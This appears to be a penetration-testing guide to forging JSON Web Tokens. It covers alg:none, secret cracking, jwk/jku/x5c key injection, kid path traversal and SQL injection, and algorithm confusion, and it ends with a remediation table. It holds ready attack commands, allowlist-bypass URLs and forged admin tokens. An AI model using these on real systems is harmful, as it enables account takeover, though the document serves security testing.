# JWT Attack Techniques — Comprehensive Methodology

## Overview

JSON Web Tokens (JWTs) are frequently misimplemented in ways that allow attacker to forge arbitrary tokens without knowing signing key. Attack surface includes: absent signature verification, algorithm confusion, injection of attacker-controlled keys via header parameters (`jwk`, `jku`, `x5c`), filesystem and SQL injection via `kid` header, and weak HMAC secrets susceptible to offline brute force. Single exploitable JWT vulnerability typically yields full authentication bypass or privilege escalation.

## JWT Structure

JWT consists of three base64url-encoded parts separated by dots:

```
<header>.<payload>.<signature>
```

**Header** — metadata including signing algorithm:

```json
{
    "alg": "RS256",
    "typ": "JWT"
}
```

**Payload** — claims about user or session:

```json
{
    "iss": "target.example.com",
    "sub": "user123",
    "role": "user",
    "isAdmin": false,
    "exp": 1648037164
}
```

**Signature** — HMAC or RSA/ECDSA signature over `base64url(header).base64url(payload)` using server's secret or private key.

Header and payload are base64url-encoded, not encrypted — anyone can decode them. Security depends entirely on signature and secrecy/integrity of signing key.

## Tooling

**Caido JWT Analyzer plugin:**

- Adds **JWT Analyzer Keys** tab for managing RSA/symmetric keys
- Adds **JSON Web Token** sub-tab in Caido Replay for editing and re-signing JWT fields inline
- Provides one-click **Attack** menu for `jwk` injection, algorithm confusion, and embedded JWK

**jwt_tool (CLI):**

```bash
# Install:
git clone https://github.com/ticarpi/jwt_tool && pip3 install -r requirements.txt

# Decode and inspect a JWT:
python3 jwt_tool.py <JWT>

# Run all automated checks:
python3 jwt_tool.py <JWT> -t https://target.example.com/api/v1/resource
```

## Indicators of Vulnerability

- JWT present in `Authorization: Bearer` header, cookies, or query parameters
- `alg: none` is accepted (test by removing signature)
- Different error responses for modified signature vs. Modified payload (suggests partial verification)
- JWKS endpoint (`/.well-known/jwks.json`) is accessible — check whether `jku` in header is followed without domain restriction
- `kid` header contains string that resembles filename or database key name
- application accepts both HS256 and RS256 tokens (algorithm confusion surface)
- Response contains JWT errors that leak implementation details (e.g., library name and version)

## Attack 1: Accepting Arbitrary Signatures (No Verification)

**Root cause:** Developer uses `decode()` instead of `verify()` (e.g., Node.js `jsonwebtoken` library). Signature is never checked.

**Steps:**
1. Intercept request with JWT in Caido Replay
2. In **JSON Web Token** tab, modify payload claims (e.g., change `"sub"` to another username, set `"isAdmin": true`)
3. Send request without re-signing — server accepts any signature

**Detection:** Modify single payload byte and observe whether server returns 200 or 401. If 200, verification is absent.

```bash
# Quick test: corrupt the signature and observe response:
# Take the JWT, change the last character of the signature, send it.
# HTTP 200 → no signature verification → proceed with arbitrary claim modification.
```

## Attack 2: `alg: none` Bypass

**Root cause:** Server accepts unsigned ("unsecured") JWTs when `alg` is set to `none`.

**Steps:**
1. Base64url-decode JWT header
2. Change `"alg"` to `"none"` (or obfuscated variant — see below)
3. Re-encode header
4. Remove signature entirely, keeping trailing dot: `<header>.<payload>.`
5. Send modified token

**Obfuscated variants to try (filter bypass):**
- `none`
- `None`
- `NONE`
- `nOnE`

Payload must still be terminated with trailing dot even when signature is empty.

**jwt_tool command:**
```bash
python3 jwt_tool.py <JWT> -X a
```

## Attack 3: Brute-Forcing Weak HS256 Secrets

**Root cause:** Application uses guessable or default HMAC secret (HS256/HS384/HS512).

**hashcat command:**
```bash
hashcat -a 0 -m 16500 <jwt> /path/to/wordlist
```

Output format on success:
```
<jwt>:<identified-secret>
```

If running hashcat second time, add `--show` to display cached results.

**Recommended wordlist:** [wallarm/jwt-secrets](https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list)

**After cracking:**
1. Modify payload claims as desired
2. Re-sign token using recovered secret (Caido JWT Analyzer plugin → edit payload → re-sign with known secret)

**jwt_tool command:**
```bash
python3 jwt_tool.py <JWT> -C -d /path/to/wordlist
```

## Attack 4: `jwk` Header Injection

**Root cause:** Server uses any public key embedded in token's `jwk` header parameter instead of validating against server-side allowlist.

**Steps:**
1. In Caido → **JWT Analyzer Keys** tab, generate new RSA key pair
2. Send request with JWT to Caido Replay
3. In **JSON Web Token** tab, modify payload as desired
4. Click **Attack** → **Embedded JWK** → select your generated RSA key
5. Send request

**What happens:** attacker's public key is embedded in `jwk` header; token is signed with attacker's private key. Misconfigured server trusts embedded key and verifies successfully.

**Manual header structure:**
```json
{
    "kid": "attacker-key-id",
    "typ": "JWT",
    "alg": "RS256",
    "jwk": {
        "kty": "RSA",
        "e": "AQAB",
        "kid": "attacker-key-id",
        "n": "<attacker RSA modulus>"
    }
}
```

## Attack 5: `jku` Header Injection

**Root cause:** Server fetches JWK Set from URL in `jku` header parameter without restricting which domains are allowed.

**Steps:**
1. Generate RSA key pair (JWT Analyzer Keys tab in Caido)
2. Host JWK Set file on attacker-controlled server:
    ```json
    {
        "keys": [
            {
                "kty": "RSA",
                "e": "AQAB",
                "kid": "<your key id>",
                "n": "<your RSA modulus>"
            }
        ]
    }
    ```
3. Set `jku` header in JWT to your URL:
    ```json
    { "alg": "RS256", "jku": "https://attacker.example.com/jwks.json", "kid": "<your key id>" }
    ```
4. Sign token with your RSA private key and send

**Bypass domain allowlist filters** using URL parsing tricks (same techniques as SSRF allowlist bypass):
```
https://trusted.example.com@attacker.example.com/jwks.json
https://attacker.example.com/trusted.example.com/../jwks.json
https://trusted.example.com#attacker.example.com/jwks.json
https://trusted.example.com.attacker.example.com/jwks.json
```

**Common legitimate JWKS endpoints to probe:**
```
/.well-known/jwks.json
/jwks.json
/oauth2/v1/certs
/discovery/v2.0/keys
```

**jwt_tool command:**
```bash
python3 jwt_tool.py <JWT> -X s -ju https://attacker.example.com/jwks.json
```

## Attack 6: `kid` Parameter — Path Traversal

**Root cause:** `kid` header value is used to look up key file on disk without sanitization, enabling directory traversal.

**Steps:**
1. Set `kid` to path traversal pointing to file with known or empty content:
    ```json
    { "kid": "../../dev/null", "alg": "HS256" }
    ```
2. Sign JWT using **empty string** as HMAC secret (`/dev/null` returns empty bytes on read)
3. Send forged token

**Why `/dev/null` works:** It is present on all Linux systems and always returns empty byte string, making signing secret predictable (empty string `""`).

**Other traversal targets to test:**
```
../../dev/null              # Linux — empty content, empty HMAC secret
../../proc/sys/kernel/ostype  # Linux — content is "Linux\n"
../../etc/hostname          # Linux — known content if hostname is known
```

**jwt_tool command:**
```bash
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -pc sub -pv administrator -S hs256 -p ""
```

## Attack 7: `kid` Parameter — SQL Injection

**Root cause:** `kid` value is interpolated into SQL query used to retrieve verification key.

**Payload example:**
```
' UNION SELECT 'attacker-secret' --
```

Set `kid` to SQL injection payload that causes database to return known string, then sign JWT with that known string as HMAC secret:

```json
{
  "alg": "HS256",
  "kid": "' UNION SELECT 'attacker-secret' -- "
}
```

Sign token using `attacker-secret` as HMAC key. Server executes injected query, receives `attacker-secret`, and uses it to verify token — which passes.

```bash
# jwt_tool with custom kid and signing secret:
python3 jwt_tool.py <JWT> -I -hc kid -hv "' UNION SELECT 'mysecret' -- " -S hs256 -p "mysecret"
```

## Attack 8: `x5c` Certificate Injection

**Root cause:** Similar to `jwk` injection — server trusts self-signed certificate chain embedded in `x5c` header instead of validating against allowlist.

`x5c` header contains base64-encoded X.509 certificate chain. Attacker can:
1. Generate self-signed X.509 certificate
2. Embed it in `x5c` header
3. Sign JWT with matching private key

Relevant CVEs: CVE-2017-2800 (Go TLS), CVE-2018-2633 (Java). Approach mirrors `jwk` injection — use Caido JWT Analyzer plugin's embedded certificate attack option.

```json
{
  "alg": "RS256",
  "x5c": [
    "<base64-encoded self-signed certificate>"
  ]
}
```

## Attack 9: Algorithm Confusion (RS256 → HS256)

**Root cause:** Server accepts both RS256 and HS256. When it sees `"alg":"HS256"`, it uses its RSA public key as HMAC secret — which attacker can obtain and use to forge tokens.

**Logic:** With HS256, signature is `HMAC(header.payload, secret)`. If server uses its RSA public key as HMAC secret when processing HS256 tokens, and attacker knows public key, attacker can produce valid signature.

**Steps:**

1. **Obtain server's RSA public key.** Common sources:
   ```bash
   # From JWKS endpoint:
   curl https://target.example.com/.well-known/jwks.json

   # From TLS certificate:
   openssl s_client -connect target.example.com:443 2>/dev/null | openssl x509 -pubkey -noout

   # Recover from two captured RS256 JWTs:
   docker run -it ttervoort/jws2pubkey "JWT1" "JWT2" | tee pubkey.jwk
   ```

2. **Convert public key to correct format** for use as HMAC secret:
 - In Caido JWT Analyzer plugin: import RSA public key → right-click → "Copy Public Key as PEM"
 - Create new Symmetric Key in JWT Analyzer plugin using PEM content as secret value

3. **In Caido JWT Analyzer plugin:**
 - Convert server's RSA public key to symmetric key object
 - In Replay, edit JWT header: change `"alg"` from `"RS256"` to `"HS256"`
 - Modify payload claims as desired (e.g., `"isAdmin": true`)
 - Re-sign using symmetric key (which holds RSA public key bytes as its secret)

4. Send and verify server accepts token

**jwt_tool command:**
```bash
python3 jwt_tool.py <JWT> -X k -pk server_public.pem
```

**Recovering public key from two tokens:**
```bash
docker run -it ttervoort/jws2pubkey "JWT1" "JWT2" | tee pubkey.jwk
# Convert JWK to PEM for jwt_tool:
python3 -c "
import json, base64
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization
# load n and e from pubkey.jwk and export as PEM
"
```

## Example Requests and Responses

**Attack 2 — alg:none:**

```http
GET /api/v1/admin HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImlzQWRtaW4iOnRydWV9.
#                      ^-- alg:none header --^  ^-- modified payload --^  ^-- empty signature (trailing dot) --^
```

**Attack 6 — kid path traversal:**

```http
GET /api/v1/admin HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJhbGciOiJIUzI1NiIsImtpZCI6Ii4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiJhZG1pbiIsImlzQWRtaW4iOnRydWV9.<HMAC_with_empty_secret>
# Header decodes to: {"alg":"HS256","kid":"../../dev/null"}
# Server reads /dev/null → empty bytes → HMAC secret = ""
# Attacker signs with empty string → valid signature
```

**Attack 9 — algorithm confusion:**

```http
GET /api/v1/admin HTTP/1.1
Host: target.example.com
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImlzQWRtaW4iOnRydWV9.<HMAC_signed_with_RSA_pubkey>
# Header changed from RS256 to HS256
# Payload: {"sub":"admin","isAdmin":true}
# Signature: HMAC-SHA256(header.payload, RSA_public_key_bytes)
# Server verifies HS256 using public key as secret → passes
```

## Validation and Impact Demonstration

**CONFIRM:** For each attack vector, test with modified payload that does not grant privilege (e.g., change `sub` to nonexistent user). If request succeeds, vulnerability is confirmed without triggering unauthorized access during testing.

**EXPLOIT progression:**
1. Identify JWT algorithm and structure
2. Select applicable attack vector based on server behavior
3. Modify payload to add `"isAdmin": true` or change `"sub"` to target account
4. Forge or re-sign using applicable technique
5. Submit and observe response — successful exploitation returns data or functionality only available to claimed role/identity

**POC structure:**
```
CONFIRM: JWT with corrupted signature accepted → no verification
MODIFY: Add "isAdmin":true to payload
FORGE: Apply applicable technique (alg:none / jwk injection / algorithm confusion)
SUBMIT: Observe admin-level response
DOCUMENT: Show before (403/non-admin data) and after (200/admin data) responses
```

## Remediation Reference

| Issue | Fix |
|-------|-----|
| Unverified signature | Always use `verify()`, never `decode()` alone |
| `alg: none` accepted | Reject tokens where `alg` is `none`; enforce explicit algorithm allowlist |
| Weak HMAC secret | Use cryptographically random secret of at least 256 bits |
| `jwk` injection | Ignore `jwk` header; use only server-side key store |
| `jku` injection | Enforce strict domain allowlist for `jku` URLs |
| `kid` path traversal | Sanitize `kid`; use allowlist; avoid filesystem lookups |
| `kid` SQL injection | Use parameterized queries for key lookup |
| Algorithm confusion | Maintain separate key sets per algorithm; reject unexpected `alg` values |
| General | Set `exp`, include `aud` claim, send tokens in headers not URL params, support token revocation |
